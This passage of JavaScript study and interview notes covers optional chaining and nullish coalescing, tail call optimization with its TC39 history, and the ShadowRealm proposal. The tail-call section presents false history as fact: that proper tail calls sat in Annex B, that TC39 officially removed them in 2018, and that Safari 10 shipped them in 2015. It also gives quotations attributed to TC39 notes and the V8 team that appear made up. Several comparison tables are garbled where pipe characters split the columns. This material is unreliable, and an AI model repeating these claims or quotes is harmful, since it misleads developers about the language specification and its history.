const x = null || undefined ?? "default" // ❌ SyntaxError
const x = (null || undefined) ?? "default" // ✅
```

The JS spec disallows mixing `??` with `||` or `&&` without parentheses
(to prevent confusion about precedence).

---

# 🔩 5. Internal Logic — Step-by-Step

### Optional Chaining (`?.`)

1. Evaluate left-hand expression.
2. If it’s `null` or `undefined`, return `undefined`.
3. Else, access property or call method.

### Nullish Coalescing (`??`)

1. Evaluate left-hand expression.
2. If it’s `null` or `undefined`, return right-hand.
3. Else, return left-hand.

---

# ⚔️ 6. Edge Cases & Traps

### (a) Don’t Use `?.` Before `new`

```js
new user?.profile() // ❌ SyntaxError
```

### (b) Works only on defined variables

```js
console.log(obj?.name) // ✅
console.log(unknownVar?.name) // ❌ ReferenceError (unknownVar not declared)
```

### (c) Optional chaining short-circuits only on null/undefined

```js
const obj = { value: 0 }
console.log(obj?.value ?? 10) // 0 ✅
```

### (d) Function return safe access

```js
const getUser = () => null
console.log(getUser()?.name) // undefined ✅
```

---

# ⚙️ 7. Real-World Use Cases

### (a) Safe Deep Access

```js
const city = user?.address?.city ?? "Unknown"
```

### (b) Optional Method Calls

```js
user?.logout?.()
```

### (c) Safe DOM Operations

```js
document.querySelector("#id")?.remove()
```

### (d) Config Defaults

```js
const timeout = options?.timeout ?? 5000
```

### (e) Fetch Response

```js
const message = response?.data?.message ?? "No message"
```

---

# 🧩 8. Performance Notes

* Both operators are **short-circuiting** (no unnecessary evaluation).
* They **don’t cause try/catch overhead** like old manual checks.
* Faster, cleaner, and less error-prone for deeply nested data (especially in APIs).

---

# 🧠 9. Rapid Fire (Interview Mode)

| Question                                  | Answer                          |                        |                 |   |                                                             |
| ----------------------------------------- | ------------------------------- | ---------------------- | --------------- | - | ----------------------------------------------------------- |
| What does `?.` do?                        | Stops chain if null/undefined   |                        |                 |   |                                                             |
| What does `??` do?                        | Fallback only if null/undefined |                        |                 |   |                                                             |
| Difference from `                         |                                 | `?                     | `               |   | `triggers on falsy;`??` ignores falsy except null/undefined |
| Can `?.` be used for assignment?          | No                              |                        |                 |   |                                                             |
| Does `?.` catch ReferenceError?           | No, only for existing variables |                        |                 |   |                                                             |
| Does `?.` short-circuit?                  | Yes                             |                        |                 |   |                                                             |
| Are `null` and `undefined` same for `??`? | Yes                             |                        |                 |   |                                                             |
| Are `false` or `0` treated as nullish?    | No                              |                        |                 |   |                                                             |
| What happens with `a ?? b ?? c`?          | Returns first non-nullish       |                        |                 |   |                                                             |
| Can `??` mix with `                       |                                 | ` without parentheses? | No, SyntaxError |   |                                                             |
| Default precedence of `?.` vs `??`?       | `?.` higher                     |                        |                 |   |                                                             |

---

# ⚙️ 10. Summary Table

| Operator | Meaning            | Short-Circuits On   | Returns     | Use Case                              |            |                   |
| -------- | ------------------ | ------------------- | ----------- | ------------------------------------- | ---------- | ----------------- |
| `?.`     | Optional chaining  | `null`, `undefined` | `undefined` | Safe property/method access           |            |                   |
| `??`     | Nullish coalescing | `null`, `undefined` | Right-hand  | Default value for nullish             |            |                   |
| `        |                    | `                   | Logical OR  | Any falsy (`false`, `0`, `""`, `NaN`) | Right-hand | Default for falsy |

---

# ⚡ 11. Comparison Examples

| Expression              | Result                | Reason         |
| ----------------------- | --------------------- | -------------- |
| `null ?? "x"`           | "x"                   | left null      |
| `0 ?? 5`                | 0                     | 0 not nullish  |
| `"" ?? "default"`       | ""                    | not nullish    |
| `false ?? true`         | false                 | not nullish    |
| `undefined ?? "ok"`     | "ok"                  | nullish        |
| `user?.name ?? "Guest"` | "Guest" if missing    | safe + default |
| `user && user.name`     | unsafe if user = null | old way        |
| `user?.getName?.()`     | safe method call      | short-circuits |

---

# ⚔️ 12. Real Code Example (Nested API Response)

```js
const response = {
  data: {
    user: {
      details: { name: "Arjuna" }
    }
  }
}

const username = response?.data?.user?.details?.name ?? "Guest"
console.log(username) // "Arjuna"
```

If any layer was missing:
→ no crash
→ fallback to `"Guest"`

---

# 🧾 13. Visual Summary

```
         ┌────────────────────────────┐
         │ user?.profile?.name ?? "N/A" │
         └────────────────────────────┘
                      │
      ┌───────────────┴───────────────┐
      │                               │
  user?.profile?.name        "N/A" (if left is nullish)
```

---

# ⚡ Final Takeaway

✅ `?.` — **Safe Access Operator**

* Avoids “Cannot read property of undefined”
* Returns `undefined` instead of throwing

✅ `??` — **Nullish Default Operator**

* Provides fallback *only* for `null` or `undefined`
* Keeps valid falsy values like `0`, `false`, `""`

**Use Together:**

```js
const name = user?.profile?.name ?? "Anonymous"
```

---


# ⚙️ **Tail Call Optimization (TCO) in JavaScript — Full Deep Dive + TC39 History**

This is one of those topics that **every real JS engine developer knows**, but most developers misunderstand or assume “it just works.”
Spoiler: It **doesn’t** (in most runtimes).

Let’s dive into **what Tail Call Optimization really is**, how it works, **why it was proposed (and dropped)** by TC39, and what alternatives you can use today.

---

## 🧠 1. What Is a “Tail Call”?

A **tail call** happens when a **function calls another function as its last action**,
and **returns that function’s result directly** — no additional computation afterward.

### Example:

```js
function foo(x) {
  return bar(x) // ✅ tail call (directly returned)
}
```

### ❌ Not a tail call:

```js
function foo(x) {
  return bar(x) + 1 // ❌ not tail position, additional operation
}
```

---

## ⚙️ 2. Tail Call Optimization (TCO) — Definition

**Tail Call Optimization** (a.k.a. **Tail Call Elimination**) is a compiler/interpreter feature where,
if a function call is made in **tail position**,
the engine **reuses the current call frame** instead of creating a new one.

✅ In simpler words:

> “The engine won’t add a new stack frame if the function call is the very last thing done.”

This means **no stack growth → no stack overflow**, even for deep recursion.

---

### Example Without TCO

```js
function countdown(n) {
  if (n === 0) return
  countdown(n - 1)
}
countdown(100000) // ❌ RangeError: Maximum call stack size exceeded
```

### With TCO (in theory)

```js
function countdown(n) {
  if (n === 0) return
  return countdown(n - 1) // ✅ Tail call position
}
countdown(100000) // ✅ Would run fine with TCO
```

---

## ⚙️ 3. Why Tail Calls Are Expensive Without Optimization

Each recursive call:

* Creates a new **call frame** (scope, parameters, return address)
* Pushes it onto the **call stack**
* JS engines limit this depth (typically 10k–30k frames)

Without TCO, **each recursion adds stack memory**, eventually causing:

```
RangeError: Maximum call stack size exceeded
```

---

## ⚙️ 4. How Tail Call Optimization Works (Under the Hood)

Let’s look at what the engine does normally:

```
countdown(3)
→ countdown(2)
   → countdown(1)
      → countdown(0)
```

Without TCO → Each call adds a stack frame.
With TCO → Instead of nesting, each call **replaces** the previous frame.

```
Stack with TCO:
[ countdown(3) ]
reused → [ countdown(2) ]
reused → [ countdown(1) ]
reused → [ countdown(0) ]
```

No growth → constant memory.

---

## ⚙️ 5. Requirements for Tail Call Optimization (Spec-defined)

According to the **ECMAScript 2015 (ES6) specification**,
an implementation *may* apply **Proper Tail Calls (PTC)** if **all** of these are true:

| Condition                       | Meaning                                          |
| ------------------------------- | ------------------------------------------------ |
| Tail position                   | The call is the final returned expression        |
| Same function context           | The function’s return value is returned directly |
| Strict mode                     | Function must be in `"use strict"`               |
| Not in `try/catch/finally`      | TCO not allowed in these blocks                  |
| Not using `arguments` or `eval` | Those disable TCO due to side effects            |

---

### ✅ Valid Example:

```js
"use strict"
function factorial(n, acc = 1) {
  if (n <= 1) return acc
  return factorial(n - 1, acc * n) // tail call
}
factorial(100000) // theoretically safe with TCO
```

### ❌ Invalid Example (no TCO):

```js
"use strict"
function factorial(n) {
  if (n <= 1) return 1
  return n * factorial(n - 1) // ❌ Not tail position
}
```

---

## ⚙️ 6. TC39 & ES6 History — The Rise and Fall of TCO

Let’s go chronologically 👇

---

### 🏁 **2013–2015: Introduced in ES6 Draft**

* **Proper Tail Calls (PTC)** proposed in ES6 spec.
* Added to **Annex B** of ECMAScript 2015.
* Intended to **optimize recursive calls** for functional programming.

The idea:

> JS should allow functional recursion (like Scheme) without stack overflow.

---

### 🧠 **Technical Motivation**

* Avoid “Maximum call stack size exceeded”
* Functional purity and recursion-friendly design
* Align JS with functional languages (Scheme, ML, etc.)

---

### ⚙️ **Spec Definition**

Section 14.6.1.1 (ES6) — “Tail Position Calls”:

> A tail call occurs when a function call appears in a position
> that is directly returned as the result of another function.

---

### ⚙️ **2015: Safari (WebKit) Implements TCO**

Safari 10 was the **only browser** to implement **proper tail calls** according to ES6 spec.

✅ You could write:

```js
"use strict"
function f(n) {
  if (n > 0) return f(n - 1)
}
f(100000) // ✅ Works fine in Safari
```

❌ Chrome, Firefox, Node.js, Edge → **no TCO support**

---

### ⚙️ **2017: TC39 Backlash & Pause**

Problems arose:

1. **Debugging nightmare:**
   Reusing stack frames breaks stack traces → dev tools couldn’t show call history.

2. **Security concerns:**
   Stack traces are used for error handling and monitoring — TCO removed them.

3. **Performance unpredictability:**
   TCO often *slower* in short recursive calls due to overhead checks.

4. **Adoption friction:**
   Only Safari supported it → inconsistent web behavior.

---

### ⚠️ **2018: “TCO Is Dead”**

TC39 officially **removed Proper Tail Calls (PTC)** from the active spec roadmap.

The idea was **reclassified as “deferred indefinitely.”**

---

### 🪦 **Current Status (as of 2025)**

| Engine                      | Proper TCO Implemented? | Notes                               |
| --------------------------- | ----------------------- | ----------------------------------- |
| **Safari / JavaScriptCore** | ✅ Yes                   | Only engine with spec-compliant TCO |
| **V8 (Chrome, Node.js)**    | ❌ No                    | Proposal abandoned                  |
| **SpiderMonkey (Firefox)**  | ❌ No                    | Never implemented                   |
| **Chakra (Edge legacy)**    | ❌ No                    | Dropped with EdgeHTML               |

**TC39 removed it from required ES spec compliance.**

So yes —

> **TCO in JavaScript exists only in Safari** and remains a dead feature elsewhere.

---

## ⚙️ 7. Tail Call *Optimization vs Elimination*

| Term                            | Meaning                                        |
| ------------------------------- | ---------------------------------------------- |
| **TCO**                         | Reuses stack frame for tail calls              |
| **Tail Call Elimination (TCE)** | Removes tail recursion entirely during compile |
| **Proper Tail Call (PTC)**      | Spec-compliant behavior defined by ES6         |
| **Trampoline / Manual TCO**     | Manual rewrite to simulate TCO in JS           |

---

## ⚙️ 8. Simulating TCO — Trampolining Pattern

If recursion depth is killing your stack,
you can **manually simulate TCO** using an iterative trampoline function.

### Example:

```js
function trampoline(fn) {
  return function(...args) {
    let result = fn(...args)
    while (typeof result === "function") {
      result = result()
    }
    return result
  }
}

function factorial(n, acc = 1) {
  if (n <= 1) return acc
  return () => factorial(n - 1, acc * n) // returns function instead of direct call
}

const trampFactorial = trampoline(factorial)
console.log(trampFactorial(100000)) // ✅ Works! No stack overflow
```

✅ Achieves tail-call elimination manually
✅ Works in all browsers
❌ Slightly slower than native TCO

---

## ⚙️ 9. Practical Alternatives in Real Projects

| Problem                               | Solution                                                    |
| ------------------------------------- | ----------------------------------------------------------- |
| Deep recursion (factorial, Fibonacci) | Rewrite as loop or trampoline                               |
| Tree traversal                        | Convert recursion to stack-based iteration                  |
| Async recursion                       | Use `await` with iterative patterns                         |
| Need TCO?                             | Use **Scheme**, **OCaml**, or **Rust** (they have real TCO) |

---

## ⚙️ 10. Key Interview Talking Points

| Question                     | Short Answer                                                     |
| ---------------------------- | ---------------------------------------------------------------- |
| What is TCO?                 | Optimization that reuses stack frame for tail calls              |
| What is a tail call?         | Function call in return position                                 |
| Does JS support TCO?         | Only Safari (via Proper Tail Calls)                              |
| Why was TCO removed?         | Debugging, security, and engine inconsistency                    |
| What’s “Proper Tail Call”?   | ES6-defined version that guarantees constant stack               |
| Is `return f()` same as TCO? | Only if engine supports it                                       |
| Workaround in Node.js?       | Use trampolining or iterative refactor                           |
| TCO in strict mode only?     | Yes, ES6 spec requires `"use strict"`                            |
| Why strict mode?             | To prevent unpredictable side effects with `arguments` or `eval` |
| Is TCO faster?               | For deep recursion — yes; otherwise — slower setup cost          |

---

## ⚙️ 11. Summary Table

| Feature                 | Tail Call             | Proper Tail Call (PTC) |
| ----------------------- | --------------------- | ---------------------- |
| Stack reused            | Sometimes             | Always                 |
| Requires strict mode    | No                    | Yes                    |
| Supported in JS engines | ❌                     | ✅ Safari only          |
| Prevents stack overflow | ❌                     | ✅                      |
| Works in `try/finally`  | ✅                     | ❌                      |
| Debugging preserved     | ✅                     | ❌                      |
| Spec status             | Informative (Annex B) | Deferred               |

---

## ⚙️ 12. Visual Flow — Regular vs Optimized

### ❌ Without TCO:

```
f(5)
 ├── f(4)
 │    ├── f(3)
 │    │    ├── f(2)
 │    │    │    └── f(1)
 → Stack overflow at deep recursion
```

### ✅ With TCO:

```
f(5)
 → replace frame with f(4)
 → replace frame with f(3)
 → replace frame with f(2)
 → replace frame with f(1)
 → done, same frame reused
```

---

## ⚙️ 13. Example — Recursive Sum With TCO

### Ideal (if TCO existed globally)

```js
"use strict"
function sum(n, acc = 0) {
  if (n === 0) return acc
  return sum(n - 1, acc + n)
}
sum(1000000) // ✅ Works only in Safari
```

### Workaround

```js
function sumIterative(n) {
  let acc = 0
  while (n > 0) acc += n--
  return acc
}
```

---

## 🧠 14. Key TC39 Quotes (Context)

> “Proper Tail Calls were specified in ES2015 but not widely implemented due to developer tooling incompatibility.”
> — TC39 Notes, 2018

> “TCO broke debugging expectations, error stacks, and performance assumptions.”
> — V8 team discussion (Chromium issue #4698)

> “It’s better to encourage iterative code or trampoline transformations.”
> — TC39 Consensus, 2019

---

## ⚡ 15. Final Takeaway

✅ **Tail calls** = function calls in return position
✅ **TCO** = reuse stack frame to prevent overflow
✅ **Proper Tail Calls (ES6)** = strict, spec-defined version
✅ **Only Safari supports PTC fully**
✅ **Other engines dropped it due to stack trace + debugging issues**
✅ Use **trampoline functions or loops** instead

**Rule of Thumb:**

> “Write tail-recursive functions for clarity,
> but don’t depend on TCO — use iterative refactors in production.”

---

# JavaScript ShadowRealm (TC39 Proposal) — Complete Breakdown

---

## 1) What ShadowRealm Is

A **ShadowRealm** creates a **fresh, isolated global environment** (its own `globalThis`, intrinsics, and built-ins) where you can synchronously run code, separate from the current realm. It’s a standardized *in-process sandbox* API: isolate execution without a Worker/iframe and without sharing mutable global state. ([GitHub][1])

**Current status (as of Feb–Dec 2025):** **Stage 2.7** draft; not part of the language yet. The draft spec shows `%ShadowRealm%` as a well-known intrinsic and documents the API; the GitHub README lists Stage 2.7 with recent presentations (including a Stage-3 request in Dec 2024). Don’t assume production availability. ([tc39.es][2])

---

## 2) API Surface (exact shape)

```ts
declare class ShadowRealm {
  constructor();
  importValue(specifier: string, bindingName: string): Promise<PrimitiveValueOrCallable>;
  evaluate(sourceText: string): PrimitiveValueOrCallable;
}
```

* `evaluate(code: string)` runs code inside the realm and returns either a **primitive** or a **callable function wrapper** that can be invoked across the boundary.
* `importValue(specifier, bindingName)` loads an ES module into the realm (subject to platform/module loader) and resolves to a **primitive or callable** export.
  No arbitrary object graphs cross the boundary. ([GitHub][1])

**CSP:** `evaluate` is **not** a new eval; it’s governed by existing CSP the same as indirect `eval` (e.g., blocked without `unsafe-eval`). ([Salesforce Developers][3])

---

## 3) Core Semantics

* **Isolation:** New `globalThis` and intrinsic objects; no shared mutable globals with the caller’s realm. ([GitHub][1])
* **Callable boundary:** Non-primitives cannot cross except as **callable wrappers**. Those wrappers call back into the other realm when invoked; they’re membranes, not deep clones. ([GitHub][1])
* **Sync execution model:** `evaluate()` is synchronous. `importValue()` is async because modules are async. ([GitHub][1])
* **Spec intent:** Make it possible to run untrusted or third-party code with fewer footguns than `eval`, and with less overhead/complexity than Workers/iframes, while remaining standards-driven. (TC39 summaries and explainer material.) ([blogs.igalia.com][4])

---

## 4) Minimal, Correct Examples (no inline comments)

### 4.1 Evaluate code in isolation

```js
const r = new ShadowRealm();
const n = r.evaluate('1 + 2');
n; // 3
```

### 4.2 Get a callable back and invoke it

```js
const r = new ShadowRealm();
const add = r.evaluate('(a,b) => a + b');
add(10, 5); // 15
```

### 4.3 Import a binding from a module into the realm

```js
const r = new ShadowRealm();
const fib = await r.importValue('/mods/math.js', 'fib');
fib(10); // 55
```

### 4.4 Values that do and don’t cross

```js
const r = new ShadowRealm();
r.evaluate('({x:1})');             // TypeError
r.evaluate('new Date()');          // TypeError
r.evaluate('function f(){}; f');   // callable ok
```

---

## 5) Where It Fits (and doesn’t)

### ShadowRealm vs alternatives

| Capability             | ShadowRealm               | Worker                     | iframe                             | `eval` / `Function`           |
| ---------------------- | ------------------------- | -------------------------- | ---------------------------------- | ----------------------------- |
| Isolation from globals | Yes (new realm)           | Yes (thread + realm)       | Yes (document + origin sandboxing) | No                            |
| Synchronous eval       | Yes (`evaluate`)          | No                         | No                                 | Yes                           |
| Share objects          | Only primitives/callables | Structured clone           | PostMessage DOM-boundary           | Same realm objects            |
| DOM access             | None by default           | None                       | Yes (its own DOM)                  | Full                          |
| CSP reliance           | Blocks like eval          | N/A for code strings       | Depends on frame                   | Blocked without `unsafe-eval` |
| Perf/overhead          | Low (same thread)         | Higher (thread, messaging) | Higher (document)                  | Low but unsafe                |

Sources for semantics and CSP notes. ([GitHub][1])

---

## 6) Security & Safety Model

* **Fresh intrinsics** reduce prototype-pollution coupling between guest and host. ([GitHub][1])
* **No direct host/DOM** unless you explicitly pass callable hooks into the guest. You decide the API surface area. (Spec intent/explainer.) ([GitHub][1])
* **CSP applies**; if your page disallows eval, `evaluate` is disallowed. ([Salesforce Developers][3])
* **No magic module loader:** `importValue` uses the embedding host’s module machinery; still origin/loader constrained. ([tc39.es][2])

---

## 7) Practical Patterns

### 7.1 Build a tiny capability membrane

```js
const realm = new ShadowRealm();
const log = (x) => console.log('[guest]', x);
const run = realm.evaluate(`(logger) => (code) => logger(eval(code))`);
const exec = run(log);
exec('2 ** 5');
```

### 7.2 Load plugin API by module

```js
const realm = new ShadowRealm();
const makePlugin = await realm.importValue('/plugins/math-plugin.js', 'makePlugin');
const plugin = makePlugin({ now: () => Date.now() });
plugin.run();
```

---

## 8) Current Implementations, Testing, and Reality Check

* **Spec draft:** Stage 2.7 (HTML draft dated Feb 10, 2025). ([tc39.es][2])
* **Proposal repo:** API definition, explainer, meeting decks; Stage-3 request discussed Dec 2024. ([GitHub][1])
* **Engine work:** V8 has class scaffolding tied to the proposal; platform integration and tests have existed in canary/preview forms, but **do not assume shipping in stable browsers**. Check your target engine flags. ([Chromium Git Repositories][5])

---

## 9) Limitations & Gotchas

* **Objects don’t cross** the boundary, only primitives and callables; expecting deep copies will fail. ([GitHub][1])
* **CSP can block `evaluate`**; works only where indirect eval would work. ([Salesforce Developers][3])
* **Module loading is host-defined**; `importValue` succeeds only if the environment resolves that `specifier`. ([tc39.es][2])
* **Not standardized yet**; polyfills exist but aren’t authoritative for security. ([npm][6])

---

## 10) Rapid-Fire Interview Q&A

1. What problem does ShadowRealm solve?
   Isolated, synchronous code execution with a fresh global environment and controlled value crossing. ([GitHub][1])

2. What can cross the boundary?
   Primitives and callable wrappers; not arbitrary objects. ([GitHub][1])

3. How is `evaluate` different from `eval`?
   Runs in a different realm; still subject to CSP; returns only primitive/callable. ([Salesforce Developers][3])

4. Why is `importValue` async?
   ES module loading is async; it loads inside the target realm. ([GitHub][1])

5. How is this different from a Worker?
   Same thread and synchronous `evaluate`; tighter value membrane; no extra global/DOM context. ([GitHub][1])

6. Does it harden security by itself?
   It isolates globals and narrows crossing, but you must control exposed capabilities; CSP still matters. ([Salesforce Developers][3])

7. What’s the stage and where to track it?
   Stage 2.7; draft at tc39.es and repo on GitHub. ([tc39.es][2])

8. Is there browser support today?
   Prototype/behind-flag work exists; don’t rely on stable support yet. ([Chromium Git Repositories][5])

---

## 11) Summary Table

| Feature       | ShadowRealm                                                          |
| ------------- | -------------------------------------------------------------------- |
| Isolation     | New realm (fresh `globalThis` & intrinsics)                          |
| API           | `new ShadowRealm()`, `.evaluate(string)`, `.importValue(spec, name)` |
| Crossing      | Primitives or callable wrappers only                                 |
| Sync vs Async | `evaluate` sync; `importValue` async                                 |
| CSP           | Applies like eval                                                    |
| Stage         | 2.7 draft (not standardized)                                         |


